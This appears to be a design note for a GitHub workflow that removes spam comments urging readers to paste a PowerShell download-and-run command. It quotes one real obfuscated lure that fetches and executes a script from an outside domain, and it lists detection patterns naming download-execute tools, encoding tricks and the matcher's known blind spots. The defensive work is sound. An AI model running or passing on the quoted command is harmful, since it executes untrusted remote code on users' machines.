# Removing comments that ask readers to run a downloaded script

Malware campaigns post a fake "fix" under bug reports: open PowerShell and
paste a one-liner that downloads a script and runs it. Issue #899 received
`iex (irm ("s{0}scan.{1}bs" -f "fc","s"))`, which fetches and runs a script
from `sfcscan.sbs`. `moderation.yml` removes such text automatically;
`moderation.js` holds the rules and `moderation.test.js` their cases.

## What is removed

| Text | Action |
| --- | --- |
| Issue comment or pull request conversation comment | Deleted |
| Issue body (`opened`, `edited`) | Replaced with a short English and Hebrew notice, closed as not planned and locked as spam. The title is replaced too if it holds the command. |

The workflow token cannot delete an issue, and nothing blocks the author: that
needs an organization-level permission which has not been granted. The step
sets `removed`, `author_id` and `author_login` outputs, and the workflow marks
where a blocking step would go.

Review comments on pull request diffs are not handled: their events run with a
read-only token for fork pull requests, which is where such comments come from.

## Who is moderated

Only a person (not a bot) whose `author_association` is `NONE`,
`FIRST_TIMER`, `FIRST_TIME_CONTRIBUTOR` or `CONTRIBUTOR`, and only when that
person is the event's sender: an owner, member or collaborator is never
moderated, and neither is text a maintainer edited. Before acting, the script
rereads the comment or issue and acts only if it still has the same author,
an untrusted association and the exact text of the event (SHA-256), and for a
comment the same `updated_at`. A text edited meanwhile is left to the run of
its own `edited` event; runs for one item are serialized.

## Detection

A text is a candidate when, after undoing PowerShell string tricks (backtick
escapes, `'a'+'b'`, `"{1}{0}" -f`, `-join`, `[char]` codes, HTML entities,
typographic dashes and quotes, invisible characters), it contains:

- **download-execute**: something that runs text as code (`iex`,
  `Invoke-Expression`, `[scriptblock]::Create`, `& (gcm i*x)`, `& ('…')`)
  within 300 characters of something that downloads (`irm`, `iwr`, `curl`,
  `wget`, `Invoke-RestMethod`, `Invoke-WebRequest`, `Net.WebClient`,
  `DownloadString`/`DownloadFile`, `HttpClient`, `Start-BitsTransfer`,
  `bitsadmin /transfer`, `certutil -urlcache`), in either order;
- **remote-hta**: `mshta` with a URL;
- **encoded-command**: `-EncodedCommand` (or a prefix such as `-enc`, `-e`)
  with base64 UTF-16 text that itself downloads or names a URL. Gesher's own
  diagnostics start PowerShell with an encoded local command, which can appear
  in logs, so an encoded command alone is not enough.

A candidate is kept when the author's own words warn about it (for example
"do not run", "malware", "scam", "not a fix", "אזהרה", "זדוני", "אל תריצו",
"אין להריץ") and do not also tell readers to run something ("Open PowerShell",
"Press Win+R", "Paste the following command", "Fix:", "פתחו את PowerShell",
"הריצו את הפקודה"). The author's words exclude fenced code, inline code,
blockquotes and HTML comments, and double-quoted text is not read as an
instruction, so a warning that quotes the command, or quotes the lure, stays.
Hidden text cannot make a text a warning, and a denial ("not malware", "לא
וירוס") is not one. A quote reply that repeats the command without a warning is
removed.

The workflow runs the job only for text containing one of `PREFILTER_TOKENS`,
and `classify()` applies the same check; a test keeps the two lists equal.
Nothing from the text is executed or fetched, at most 65536 characters are
read, and the log records the author, the item and the text's SHA-256, never
the text.

## Limits

A string matcher can be evaded by someone who tries: a command name built at
run time, a download saved to a file and started separately, or a lure that
names no command. A warning word in the author's own words together with an
instruction that is only inside a blockquote is also kept. Such text needs
manual removal. A removed comment cannot be
restored from the log; GitHub's notification email of the comment still holds
it. A replaced issue body stays in the issue's edit history, where a
maintainer can restore it after a mistake or delete the revision.

Validation:

```text
node --test .github/scripts/moderation.test.js
python3 .github/scripts/test_automerge_workflows.py
```
